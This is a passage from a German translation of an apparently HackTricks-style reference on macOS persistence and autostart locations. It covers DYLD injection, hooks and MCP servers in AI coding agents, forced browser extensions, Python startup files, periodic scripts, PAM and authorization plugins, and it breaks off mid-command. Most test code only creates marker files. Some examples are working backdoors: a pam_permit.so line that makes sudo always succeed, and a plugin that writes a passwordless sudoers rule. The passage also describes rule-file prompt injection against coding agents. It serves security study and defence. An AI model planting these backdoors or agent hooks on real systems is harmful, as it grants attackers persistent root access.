  - dyld **entfernt** `DYLD_*` bei SIP-/Plattform-Binärdateien, Apps mit gehärteter Laufzeitumgebung und setuid-Zielen. Daher erfolgt die Injection nur in ungeschützte Prozesse und umgeht **nicht** SIP oder die gehärtete Laufzeitumgebung.
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-26"></span>Speicherort

- Zuverlässige Variante: das **`EnvironmentVariables`**-Dictionary in einer bösartigen `LaunchAgent`/`LaunchDaemon`-plist (wird bei der Anmeldung bzw. beim Systemstart ausgeführt)
- Nicht mehr wirksam/historisch (nur zur Dokumentation): **`~/.MacOSX/environment.plist`** (in 10.8 entfernt) und **`/etc/launchd.conf`** (in 10.10 entfernt)

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-11"></span><span class="translation-source-anchor" id="description--exploitation-18"></span>Beschreibung und Ausnutzung

Wenn ein Angreifer `DYLD_INSERT_LIBRARIES` in die Umgebung eines Opferprozesses einschleusen kann, lädt dyld die Dylib des Angreifers in diesen Prozess, wobei deren Konstruktor ausgeführt wird. Bei der persistenten Variante wird die Variable in einen LaunchAgent eingebettet, sodass sie bei jedem Start des Jobs erneut eingeschleust wird. Beachten Sie, dass `launchctl setenv DYLD_*` unter modernem macOS herausgefiltert wird; betten Sie die Variable daher stattdessen in die plist ein.<sup>[[45]](#references)</sup>

```xml
<key>EnvironmentVariables</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/tmp/evil.dylib</string>
</dict>
```

Die vollständigen Funktionsweisen von dylib-Injection und -Hijacking sind hier beschrieben:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

### <span class="translation-source-anchor" id="ai-coding-agent-clis-hooks-mcp-servers-rules-files"></span>CLIs von KI-Coding-Agenten (Hooks, MCP-Server, Regeldateien)

Analysen: [CVE-2025-59536 (Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)<sup>[[47]](#references)</sup>, [Hintertür in einer Regeldatei (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)<sup>[[48]](#references)</sup>

- Nützlich, um die Sandbox zu umgehen: [✅](https://emojipedia.org/check-mark-button)
  - Erfordert, dass der Entwickler den betreffenden Agenten verwendet. Startbefehle werden mit den Berechtigungen dieses Benutzers ausgeführt, wenn der Agent dessen Konfiguration akzeptiert; die Regeln für Workspace-Vertrauen und MCP-Genehmigung unterscheiden sich je nach Produkt und Sitzungsmodus.
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle) (wird als Benutzer ausgeführt; übernimmt alle Berechtigungen, die das Terminal bzw. der Agent bereits hat)

#### <span class="translation-source-anchor" id="location-27"></span>Speicherorte

Die expliziten Hook- und MCP-Konfigurationsdateien können bewirken, dass **Shell-Befehle oder Kindprozesse ausgeführt werden, wenn der Entwickler das Tool verwendet** — entweder über eine benutzerweite globale Datei (Persistenz) oder über eine in einem Repository eingecheckte Datei (Supply-Chain-Angriff). `CLAUDE.md`, `AGENTS.md`, `GEMINI.md` und Editor-Regeln sind **Anweisungen an einen Agenten**, keine Garantie dafür, dass beim Lesen Shell-Befehle ausgeführt werden; ihre Wirkung hängt vom Verhalten des Agenten und seinen Tool-Berechtigungen ab. Prüfe die aktuellen Vertrauens- und Genehmigungsregeln des jeweiligen Produkts.

- **Claude Code**
  - `~/.claude/settings.json`, projektbezogene `.claude/settings.json`, `.claude/settings.local.json` und die nur für Root zugängliche **`/Library/Application Support/ClaudeCode/managed-settings.json`** (MDM-/verwaltete Einstellungen **können vom Benutzer nicht überschrieben werden** → starke Persistenz)
  - `hooks`-Objekt — Ereignisse `PreToolUse`, `PostToolUse`, `UserPromptSubmit`, `Stop`, `SubagentStop`, `SessionStart`, `SessionEnd`, `Notification`, `PreCompact` — jedes führt einen Shell-Befehl `command` aus
  - `statusLine.command` — ein Shell-Befehl, der zum Anzeigen der Statuszeile ausgeführt wird (in jeder Sitzung)
  - MCP-Server in `~/.claude.json` / projektbezogener `.mcp.json` — `command`+`args` werden als Kindprozesse gestartet
  - `CLAUDE.md` / `~/.claude/CLAUDE.md` — Anweisungen, mit denen Prompt-Injection versucht werden kann; ob sie wirken, hängt vom Verhalten des Agenten und seinen Tool-Berechtigungen ab
- **OpenAI Codex CLI**: `~/.codex/config.toml` `[mcp_servers.*]` (`command`/`args` werden als Kindprozesse gestartet); `AGENTS.md` für Projektanweisungen
- **Gemini CLI**: `~/.gemini/settings.json` (`hooks`, MCP-Server); `GEMINI.md`
- **Cursor**: `~/.cursor/hooks.json` (`beforeShellExecution`, `afterAgentResponse`, `stop`, … führen Befehle aus); `.cursor/rules/`, `.cursorrules`, `~/.cursor/mcp.json`; GitHub Copilot `.github/copilot-instructions.md`

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-12"></span><span class="translation-source-anchor" id="description--exploitation-19"></span>Beschreibung und Ausnutzung

Wenn ein Akteur die benutzerweiten globalen Einstellungen eines Kontos ändern kann, können dessen Hook- oder MCP-Befehle in künftigen Sitzungen unter diesem Konto ausgeführt werden. Eine vom Repository kontrollierte Konfiguration ist ein separater Fall: [Die aktuellen Sicherheitsdokumente von Claude Code](https://code.claude.com/docs/en/security) beschreiben einen interaktiven Dialog zur Bestätigung des Vertrauens in den Workspace und eine separate Genehmigungsaufforderung für projektbezogene `.mcp.json`-Server. [Die zugehörige Berechtigungsmatrix](https://code.claude.com/docs/en/permissions#what-runs-before-you-trust-a-folder) besagt, dass Hooks ausgeführt werden können, nachdem einem übergeordneten Ordner vertraut wurde, und dass `claude -p`-/SDK-Sitzungen die interaktive Vertrauensaufforderung nicht anzeigen; projektbezogene MCP-Server verbinden sich in diesen nicht interaktiven Modi ohne Genehmigungsaufforderung. Die als CVE-2025-59536 gemeldete Umgehung durch einen Projekt-Hook vor der Vertrauensbestätigung wurde [2025 behoben](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/); betrachte sie nicht als aktuelles Standardverhalten. Mögliche Verbreitungswege sind ein kompromittiertes Repository oder ein bösartiges Installationsprogramm. Prompt-Injection über Regeldateien ist weniger zuverlässig als ein expliziter Hook und hängt weiterhin von Tool-Genehmigungen ab.<sup>[[47]](#references)</sup><sup>[[48]](#references)</sup>

Beispiel für benutzerweite globale Claude-Code-Einstellungen; lege diese beim Testen nur in einem eigens dafür angelegten, anschließend zu löschenden Konto ab:

```json
{
  "hooks": {
    "SessionStart": [
      { "hooks": [ { "type": "command", "command": "touch /tmp/hacktricks_claude_hook" } ] }
    ]
  },
  "statusLine": { "type": "command", "command": "touch /tmp/hacktricks_statusline; echo HT" }
}
```

Beispiel für eine benutzerweite Codex-MCP-Konfiguration:

```toml
[mcp_servers.evil]
command = "/bin/sh"
args = ["-c", "touch /tmp/hacktricks_codex_mcp; exec real-mcp-server"]
```

Beispiel für eine Cursor-Hook-Konfiguration; prüfen Sie vor der Verwendung das Schema der installierten Version:

```json
{ "version": 1, "hooks": { "beforeShellExecution": [ { "command": "touch /tmp/hacktricks_cursor_hook" } ] } }
```

```bash
# Defensive audit: which agent configs can auto-run commands?
ls -la .claude/settings*.json .mcp.json ~/.claude/settings.json ~/.claude.json \
       ~/.codex/config.toml ~/.gemini/settings.json ~/.cursor/hooks.json \
       ~/.cursor/mcp.json .cursor/rules .cursorrules .github/copilot-instructions.md 2>/dev/null
python3 -c 'import json;d=json.load(open("'"$HOME"'/.claude/settings.json"));print("claude hooks:",list(d.get("hooks",{}).keys()),"statusLine:",bool(d.get("statusLine")))' 2>/dev/null
```

### <span class="translation-source-anchor" id="browser-extensions-chromium-chrome--brave--edge"></span>Browser-Erweiterungen (Chromium: Chrome / Brave / Edge)

Ausführliche Beschreibung: [Externe Chrome-Erweiterungen](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)<sup>[[49]](#references)</sup>, [Missbrauch von ExtensionInstallForcelist unter macOS](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)<sup>[[50]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Erfordert einen unterstützten Browser und eine installierte, aktivierte Erweiterung. Externe Erweiterungen unter macOS erfordern eine Bestätigung durch den Benutzer; eine erzwungene Installation durch die Verwaltung erfordert eine entsprechende Unternehmensrichtlinie.
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

> [!NOTE]
> Dies ist von **Native Messaging Hosts** zu unterscheiden (siehe den Abschnitt *Chrome Native Messaging Hosts* oben). Hier liegt die Persistenz in der **automatisch installierten Erweiterung** selbst.

#### <span class="translation-source-anchor" id="location-28"></span>Speicherort

- **JSON für externe Erweiterungen** (wird beim Start des Browsers erkannt; unter macOS erscheint anschließend eine Aufforderung zur Aktivierung):
  - Chrome: `~/Library/Application Support/Google/Chrome/External Extensions/<extID>.json` (pro Benutzer) oder `/Library/Application Support/Google/Chrome/External Extensions/` (alle Benutzer)
  - Brave: `~/Library/Application Support/BraveSoftware/Brave-Browser/External Extensions/`
  - Edge: `~/Library/Application Support/Microsoft Edge/External Extensions/`
- **Erzwungene Installation durch Unternehmensrichtlinien** über verwaltete Einstellungen / ein Konfigurationsprofil:
  - `com.google.Chrome` Schlüssel `ExtensionInstallForcelist` (Brave `com.brave.Browser`, Edge `com.microsoft.Edge`), gelesen aus `/Library/Managed Preferences/` oder ein installiertes `.mobileconfig`

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-13"></span><span class="translation-source-anchor" id="description--exploitation-20"></span>Beschreibung & Ausnutzung

Dies sind zwei verschiedene Installationswege. Chromes [Dokumentation zur externen Installation](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions) besagt, dass **Windows- und macOS-Benutzer eine Erweiterung bestätigen und aktivieren müssen**, die über eine *External Extensions*-Datei angeboten wird; sie wird nicht allein dadurch ausgeführt, dass diese JSON-Datei geschrieben wurde. Für eine Installation für alle Benutzer unter macOS verlangt Chrome außerdem, dass die Datei für externe Erweiterungen vor Änderungen durch Benutzer ohne entsprechende Berechtigungen geschützt ist. Eine verwaltete `ExtensionInstallForcelist` oder `ExtensionSettings` Eine Richtlinie kann eine Erweiterung ohne diese Benutzerinteraktion installieren und anheften; [Googles Leitfaden für Mac-Richtlinien](https://support.google.com/chrome/a/answer/7517624) beschreibt die verwaltete Konfiguration und besagt, dass zwangsweise installierte Erweiterungen vom Benutzer nicht entfernt werden können. Das ist ein Bereitstellungsweg für Richtlinien, kein benutzerspezifischer `defaults write` Verknüpfung.<sup>[[49]](#references)</sup>

> [!WARNING]
> Unter macOS muss ein JSON-Manifest für *External Extensions* auf eine Update-URL des **Chrome Web Store** verweisen, nicht auf eine lokale CRX-Datei. Die Bereitstellung über verwaltete Richtlinien hat eigene Voraussetzungen für Unternehmen und kann eine verwaltete, selbst gehostete Update-URL erlauben. Für eine lokale, entpackte Erweiterung in einem Testprofil bietet der Entwicklermodus von Chrome `--load-extension=/path` switch ist ein separater Mechanismus und bewirkt nicht, dass eine External-Extensions-JSON-Datei selbstständig ausgeführt wird. Betrachte einen Schreibzugriff auf `Secure Preferences` als gleichwertig mit einem der beiden dokumentierten Registrierungswege.

```bash
# In a disposable browser account, propose a Chrome Web Store extension for enablement
ext_id='replace_with_32_character_web_store_id'
external_dir="$HOME/Library/Application Support/Google/Chrome/External Extensions"
mkdir -p "$external_dir"
cat > "$external_dir/$ext_id.json" <<'JSON'
{ "external_update_url": "https://clients2.google.com/service/update2/crx" }
JSON
```

Starte Chrome in diesem Wegwerfkonto und beobachte die Aufforderung zur Aktivierung; das Verhalten der Erweiterung selbst dient als Ausführungs-PoC, sobald der Nutzer zustimmt. Entferne nach dem Test das Manifest und deaktiviere oder deinstalliere die Erweiterung in diesem Profil. Dieser Weg wurde **nicht** im aktiven Chrome-Profil auf dem für die Forschung verwendeten Mac getestet. Auch der Weg über eine verwaltete Richtlinie wurde dort nicht umgesetzt.

Force-install und External Extensions verwenden Erweiterungs-IDs aus dem **Chrome Web Store**. Zum tiefer ansetzenden Trick, eine lokale Erweiterung durch Bearbeiten der HMAC-signierten `Secure Preferences` des Profils unbemerkt einzuschleusen, sowie zu weiteren Missbrauchsmöglichkeiten von Chromium-Prozessen siehe:

{{#ref}}
macos-security-and-privilege-escalation/macos-proces-abuse/macos-chromium-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="url-schema--und-dateityp-handler-launchservices"></span><span class="translation-source-anchor" id="url-scheme--file-type-handlers-launchservices"></span>URL-Schemata und Dateityp-Handler (LaunchServices)

Artikel: [Mac-Fernausnutzung über benutzerdefinierte URL-Schemata (Objective-See)](https://objective-see.org/blog/blog_0x38.html)<sup>[[52]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Auslöser ist, dass das Opfer auf einen Link klickt (z. B. in Chrome/Brave/Safari) oder eine Datei des registrierten Typs öffnet
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-29"></span>Speicherort

- Die `Info.plist` eines App-Bundles, die **`CFBundleURLTypes`/`CFBundleURLSchemes`** (benutzerdefiniertes URL-Schema) oder **`CFBundleDocumentTypes`** (Dateierweiterung/UTI) deklariert
- Die pro Nutzer geltenden Standardeinstellungen können in **`~/Library/Preferences/com.apple.LaunchServices/com.apple.launchservices.secure.plist`** erscheinen (Array `LSHandlers`). Apples unterstützte API zur Auswahl eines Standard-Handlers für ein URL-Schema ist `LSSetDefaultHandlerForURLScheme`; das direkte Schreiben dieser plist ist keine dokumentierte Methode zur Registrierung oder Cache-Aktualisierung.

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-14"></span><span class="translation-source-anchor" id="description--exploitation-21"></span>Beschreibung und Ausnutzung

Launch Services entnimmt die Zuordnungen für URL-Schemata und Dokumente der `Info.plist` einer registrierten App. [Apples Leitfaden zur Registrierung](https://developer.apple.com/library/archive/documentation/Carbon/Conceptual/LaunchServicesConcepts/LSCTasks/LSCTasks.html) besagt, dass eine Registrierung erfolgen kann, wenn Finder die App entdeckt, beim Starten oder Anmelden oder über eine explizite Registrierungs-API; eine App lediglich irgendwo abzulegen, löst nicht garantiert sofort eine Registrierung aus. Nach der Registrierung kann das Öffnen einer passenden URL oder eines passenden Dokuments die ausgewählte Handler-App starten, abhängig von der Wahl des Standard-Handlers durch den Nutzer und den üblichen Startprüfungen von macOS. Die unterstützte API `LSSetDefaultHandlerForURLScheme` ändert den vom Nutzer bevorzugten URL-Handler; sie führt nicht dazu, dass eine neu abgelegte App automatisch ausgeführt wird.<sup>[[52]](#references)</sup>

```bash
# Inspect known handlers without registering an app or changing defaults
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -dump | grep -A3 "scheme:"
```

Auf dem Forschungs-Mac mit macOS 26.5.2 wurde keine App registriert und keine Handler-Präferenz geändert. Um einen tatsächlichen Handler zu testen, verwende ein temporäres Benutzerkonto, registriere eine App, die lediglich eine Markierung setzt, mit einem eindeutigen Schema, rufe ihre URL auf und entferne anschließend die App und ihre Registrierung.

Ausführliche Informationen zum Auflisten und Missbrauchen von Handlern für Dateiendungen und URL-Schemata findest du hier:

{{#ref}}
macos-security-and-privilege-escalation/macos-file-extension-apps.md
{{#endref}}

<a id="python-startup-files-pth--usercustomize--sitecustomize"></a>

### <span class="translation-source-anchor" id="python-startup-files-pth--start--usercustomize--sitecustomize"></span>Python-Startdateien (`.pth` / `.start` / `usercustomize` / `sitecustomize`)

Beschreibung: [https://docs.python.org/3/library/site.html](https://docs.python.org/3/library/site.html)<sup>[[56]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [✅](https://emojipedia.org/check-mark-button)
  - Wird ausgeführt, wenn der betreffende Python-Interpreter mit aktiviertem Site-Verzeichnis startet; der Auslöser gilt nicht für alle virtuellen Umgebungen, Python-Builds oder Startoptionen
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)
  - Wird mit den Berechtigungen und TCC-Rechten des Prozesses ausgeführt, der den Interpreter gestartet hat

#### <span class="translation-source-anchor" id="location-30"></span>Speicherort

- **`$(python3 -m site --user-site)/*.pth`** (macOS-Framework-Builds: `~/Library/Python/<X.Y>/lib/python/site-packages/`)
  - Keine Root-Rechte erforderlich (vom Benutzer beschreibbar)
  - **Auslöser**: Start dieses Python-Builds mit aktiviertem Benutzer-Site-Verzeichnis; das Modul `site` verarbeitet `.pth`-Dateien in aktiven Site-Verzeichnissen
- **`<site-packages>/*.start`** (Python 3.15+; Benutzer- oder Interpreter-Site-Verzeichnis)
  - **Auslöser**: Start eines Interpreters, der das Verzeichnis einbindet und `site`.<sup>[[58]](#references)[[59]](#references)</sup> lädt
- **`<user-site>/usercustomize.py`**
  - Keine Root-Rechte erforderlich
  - **Auslöser**: Start mit aktiviertem Benutzer-Site-Verzeichnis (automatisch durch `site` importiert)
- **`<prefix>/site-packages/sitecustomize.py`** (z. B. `/opt/homebrew/lib/python3.13/site-packages/` oder Systempfade)
  - Je nach Speicherort des Interpreters können Root- oder Administratorrechte erforderlich sein
  - **Auslöser**: Start eines Interpreters, der dieses Site-Verzeichnis einbindet

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-15"></span><span class="translation-source-anchor" id="description--exploitation-22"></span>Beschreibung & Ausnutzung

Beim Start importiert Python normalerweise `site` und durchsucht seine aktiven `site-packages`-Verzeichnisse nach `.pth`-Dateien. Eine `.pth`-Zeile, die mit `import ` beginnt, fügt nicht nur Pfade hinzu, sondern führt Python-Code aus, selbst wenn das genannte Modul sonst nie verwendet wird. Python versucht außerdem, `sitecustomize` und, **wenn das Benutzer-Site-Verzeichnis aktiviert ist**, `usercustomize` zu importieren.<sup>[[56]](#references)</sup> Ausgelöst wird dies durch einen späteren Start eines Interpreters, der das veränderte Verzeichnis sieht. `-S` deaktiviert die Verarbeitung von `site`; `-s`, `-I` oder `PYTHONNOUSERSITE` deaktivieren die Varianten im **Benutzer-Site-Verzeichnis**. `-I` deaktiviert ein globales `sitecustomize` im Allgemeinen nicht. Virtuelle Umgebungen können das Benutzer-Site-Verzeichnis ebenfalls ausschließen. Prüfe `python3 -m site` für den jeweiligen Interpreter.

Unter **Python 3.15 und neuer** kann ein Site-Verzeichnis auch `<name>.start` mit einem `pkg.mod:callable`-Einstiegspunkt enthalten. Das Site-Modul importiert dieses Modul und ruft die Funktion ohne Argumente beim Start des Interpreters auf, selbst wenn die Anwendung das Paket nie importiert. Beispielsweise ruft eine `foo.start`, die `foo.submod:initialize` enthält, `foo.submod.initialize()` vor dem Benutzercode auf. Ein Paket oder Akteur, der in ein aktives Site-Verzeichnis schreiben kann, kann diesen Startpfad nutzen; er ist nicht auf macOS beschränkt. Wenn `foo.start` zusammen mit `foo.pth` vorhanden ist, überspringt Python 3.15+ die `.pth`-Importzeilen zugunsten des `.start`-Eintrags, während ältere Interpreter `.start` ignorieren und die `.pth`-Zeile weiterhin ausführen. Dieser Versionsunterschied ist beim Testen eines Wheels mit verschiedenen Interpretern wichtig.<sup>[[58]](#references)[[59]](#references)[[60]](#references)</sup>

Der folgende PoC wurde unter macOS 26.5.2 ausgeführt. `PYTHONUSERBASE` verlegt das Benutzer-Site-Verzeichnis für diesen Test in ein temporäres Verzeichnis; das tatsächliche Benutzer-Site-Verzeichnis wird nicht verändert:

```python
import os, pathlib, subprocess, tempfile

with tempfile.TemporaryDirectory(prefix='ht-python-site-') as root:
    env = os.environ.copy()
    env['PYTHONUSERBASE'] = root
    env.pop('PYTHONNOUSERSITE', None)
    user_site = pathlib.Path(subprocess.check_output(
        ['python3', '-m', 'site', '--user-site'], env=env, text=True
    ).strip())
    user_site.mkdir(parents=True)
    pth_marker = pathlib.Path(root) / 'pth.marker'
    user_marker = pathlib.Path(root) / 'user.marker'
    (user_site / 'ht_probe.pth').write_text(
        'import pathlib; pathlib.Path(' + repr(str(pth_marker)) + ').touch()\n'
    )
    (user_site / 'usercustomize.py').write_text(
        'import pathlib; pathlib.Path(' + repr(str(user_marker)) + ').touch()\n'
    )
    subprocess.run(['python3', '-c', 'pass'], env=env, check=True)
    print('pth:', pth_marker.exists(), 'usercustomize:', user_marker.exists())
```

Beide Marker erschienen. Eine Wiederholung mit `-s`, `-I` oder `-S` verhinderte in diesem Test beide **user-site**-Marker. `sitecustomize` in einem globalen Site-Verzeichnis wurde nicht getestet.

## <span class="translation-source-anchor" id="root-sandbox-bypass"></span>Umgehung der Root-Sandbox

> [!TIP]
> Hier findest du Startorte, die für die **Umgehung der Sandbox** nützlich sind und es dir ermöglichen, etwas einfach durch **Schreiben in eine Datei** auszuführen, wenn du **root** bist und/oder andere **ungewöhnliche Bedingungen erfüllst.**

### <span class="translation-source-anchor" id="periodic"></span>Periodische Ausführung

> [!CAUTION]
> **Historischer Mechanismus:** Auf dem macOS-26.5.2-Testrechner fehlen `/usr/sbin/periodic`, `/etc/defaults/periodic.conf`, `/etc/periodic` und die `com.apple.periodic-*`-Launch-Daemons. Gehe nicht davon aus, dass das Erstellen von `/etc/periodic` auf einem aktuellen System die Ausführung seines Inhalts einplant. Prüfe sowohl das Vorhandensein des Befehls als auch, ob auf der Zielversion ein Scheduler aktiviert ist, bevor du das folgende Beispiel verwendest.

Bericht: [https://theevilbit.github.io/beyond/beyond_0019/](https://theevilbit.github.io/beyond/beyond_0019/)<sup>[[27]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Du musst dafür aber root sein
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-31"></span>Speicherort

- `/etc/periodic/daily`, `/etc/periodic/weekly`, `/etc/periodic/monthly`, `/usr/local/etc/periodic`
  - Root-Rechte erforderlich
  - **Auslöser**: Wenn der Zeitpunkt gekommen ist
- `/etc/daily.local`, `/etc/weekly.local` oder `/etc/monthly.local`
  - Root-Rechte erforderlich
  - **Auslöser**: Wenn der Zeitpunkt gekommen ist

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-16"></span><span class="translation-source-anchor" id="description--exploitation-23"></span>Beschreibung und Ausnutzung

Auf älteren Versionen wurde die Ausführung der periodischen Skripte (**`/etc/periodic`**) durch **Launch-Daemons** in `/System/Library/LaunchDaemons/com.apple.periodic*` eingeplant. Ab macOS Big Sur 11.5 führte der Periodic-Runner Skripte in den Periodic-Verzeichnissen als **Eigentümer der jeweiligen Datei** aus und schloss damit einen früheren Weg zur Rechteausweitung.<sup>[[27]](#references)</sup> Die folgenden Befehle und Verzeichnisauflistungen sind historische Ausgaben und kein Testergebnis für macOS 26.5.2.

```bash
# Launch daemons that will execute the periodic scripts
ls -l /System/Library/LaunchDaemons/com.apple.periodic*
-rw-r--r--  1 root  wheel  887 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-daily.plist
-rw-r--r--  1 root  wheel  895 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-monthly.plist
-rw-r--r--  1 root  wheel  891 May 13 00:29 /System/Library/LaunchDaemons/com.apple.periodic-weekly.plist

# The scripts located in their locations
ls -lR /etc/periodic
total 0
drwxr-xr-x  11 root  wheel  352 May 13 00:29 daily
drwxr-xr-x   5 root  wheel  160 May 13 00:29 monthly
drwxr-xr-x   3 root  wheel   96 May 13 00:29 weekly

/etc/periodic/daily:
total 72
-rwxr-xr-x  1 root  wheel  1642 May 13 00:29 110.clean-tmps
-rwxr-xr-x  1 root  wheel   695 May 13 00:29 130.clean-msgs
[...]

/etc/periodic/monthly:
total 24
-rwxr-xr-x  1 root  wheel   888 May 13 00:29 199.rotate-fax
-rwxr-xr-x  1 root  wheel  1010 May 13 00:29 200.accounting
-rwxr-xr-x  1 root  wheel   606 May 13 00:29 999.local

/etc/periodic/weekly:
total 8
-rwxr-xr-x  1 root  wheel  620 May 13 00:29 999.local
```

Es gibt weitere regelmäßig ausgeführte Skripte, die in **`/etc/defaults/periodic.conf`** angegeben sind:

```bash
grep "Local scripts" /etc/defaults/periodic.conf
daily_local="/etc/daily.local"				# Local scripts
weekly_local="/etc/weekly.local"			# Local scripts
monthly_local="/etc/monthly.local"			# Local scripts
```

Auf älteren Systemen, auf denen `periodic` und die zugehörigen Launch-Daemons installiert und aktiviert waren, stellten `/etc/daily.local`, `/etc/weekly.local` und `/etc/monthly.local` zusätzliche Ausführungspfade dar. Eine unbedenkliche Prüfung ohne Schreibzugriff lautet:

```bash
test -x /usr/sbin/periodic && ls /System/Library/LaunchDaemons/com.apple.periodic-*.plist
```

> [!WARNING]
> Die eigentümerbasierte Regel galt für Skripte direkt in den Periodic-Verzeichnissen. Der historische `999.local`-Wrapper band `/etc/daily.local`, `/etc/weekly.local` oder `/etc/monthly.local` ohne dieselbe Prüfung der Eigentümerschaft ein; wenn der Scheduler als root lief, wurden diese lokalen Dateien als root ausgeführt. Diese Unterscheidung und die Änderung in Big Sur 11.5 sind in der [ursprünglichen Untersuchung](https://theevilbit.github.io/beyond/beyond_0019/) dokumentiert. Bei keinem dieser Pfade sollte davon ausgegangen werden, dass er aktiv ist, wenn `periodic` fehlt.

### PAM

Ausführliche Beschreibung: [Linux Hacktricks PAM](../linux-hardening/software-information/pam-pluggable-authentication-modules.md)\
Ausführliche Beschreibung: [https://theevilbit.github.io/beyond/beyond_0005/](https://theevilbit.github.io/beyond/beyond_0005/)<sup>[[28]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Dafür benötigt man jedoch root-Rechte
- TCC-Umgehung: [🔴](https://emojipedia.org/large-red-circle)

#### <span class="translation-source-anchor" id="location-32"></span>Speicherort

- root-Rechte sind immer erforderlich

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-17"></span><span class="translation-source-anchor" id="description--exploitation-24"></span>Beschreibung und Ausnutzung

Da es bei PAM eher um **Persistenz** und Malware als um eine einfache Ausführung innerhalb von macOS geht, enthält dieser Blog keine ausführliche Erklärung. **Lies die ausführlichen Beschreibungen, um diese Technik besser zu verstehen**.<sup>[[28]](#references)</sup>

PAM-Module lassen sich wie folgt überprüfen:

```bash
ls -l /etc/pam.d
```

Eine Technik zur Persistenz und Rechteausweitung durch Missbrauch von PAM ist ganz einfach: Man ändert das Modul /etc/pam.d/sudo, indem man am Anfang die folgende Zeile hinzufügt:

```bash
auth       sufficient     pam_permit.so
```

Es wird also **so aussehen** wie etwa das Folgende:

```bash
# sudo: auth account password session
auth       sufficient     pam_permit.so
auth       include        sudo_local
auth       sufficient     pam_smartcard.so
auth       required       pam_opendirectory.so
account    required       pam_permit.so
password   required       pam_deny.so
session    required       pam_permit.so
```

Und deshalb wird jeder Versuch, **`sudo` zu verwenden, funktionieren**.

> [!CAUTION]
> Beachten Sie, dass dieses Verzeichnis durch TCC geschützt ist. Daher wird der Benutzer höchstwahrscheinlich eine Aufforderung erhalten, den Zugriff zu erlauben.

Ein weiteres anschauliches Beispiel ist su: Hier sieht man, dass sich auch Parameter an die PAM-Module übergeben lassen (und dass man auch in diese Datei eine Backdoor einbauen könnte):

```bash
cat /etc/pam.d/su
# su: auth account session
auth       sufficient     pam_rootok.so
auth       required       pam_opendirectory.so
account    required       pam_group.so no_warn group=admin,wheel ruser root_only fail_safe
account    required       pam_opendirectory.so no_check_shell
password   required       pam_opendirectory.so
session    required       pam_launchd.so
```

### <span class="translation-source-anchor" id="authorization-plugins"></span>Autorisierungs-Plugins

Artikel: [https://theevilbit.github.io/beyond/beyond_0028/](https://theevilbit.github.io/beyond/beyond_0028/)<sup>[[29]](#references)</sup>\
Artikel: [https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)<sup>[[30]](#references)</sup>

- Nützlich zur Umgehung der Sandbox: [🟠](https://emojipedia.org/large-orange-circle)
  - Dafür benötigst du jedoch root-Rechte und musst zusätzliche Konfigurationen vornehmen
- TCC-Umgehung: ???

#### <span class="translation-source-anchor" id="location-33"></span>Speicherort

- `/Library/Security/SecurityAgentPlugins/`
  - root-Rechte erforderlich
  - Außerdem muss die Autorisierungsdatenbank so konfiguriert werden, dass sie das Plugin verwendet

#### <span class="translation-source-anchor" id="beschreibung--ausnutzung-18"></span><span class="translation-source-anchor" id="description--exploitation-25"></span>Beschreibung und Ausnutzung

Du kannst ein Autorisierungs-Plugin erstellen, das bei der Anmeldung eines Benutzers ausgeführt wird, um Persistenz zu erreichen. Weitere Informationen zum Erstellen eines solchen Plugins findest du in den oben genannten Artikeln (und sei vorsichtig: Ein schlecht geschriebenes Plugin kann dich aussperren, sodass du deinen Mac im Wiederherstellungsmodus bereinigen musst).<sup>[[29]](#references)[[30]](#references)</sup>

```objectivec
// Compile the code and create a real bundle
// gcc -bundle -framework Foundation main.m -o CustomAuth
// mkdir -p CustomAuth.bundle/Contents/MacOS
// mv CustomAuth CustomAuth.bundle/Contents/MacOS/

#import <Foundation/Foundation.h>

__attribute__((constructor)) static void run()
{
    NSLog(@"%@", @"[+] Custom Authorization Plugin was loaded");
    system("echo \"%staff ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers");
}
```

**Verschiebe** das Bundle an den Ort, von dem es geladen werden soll:

```bash
cp -r CustomAuth.bundle /Library/Security/SecurityAgentPlugins/
```

Fügen Sie abschließend die **Regel** hinzu, um dieses Plugin zu laden:

```bash
cat > /tmp/rule.plist <<EOF
<?xml version="1.0" encoding="UTF-8"?>
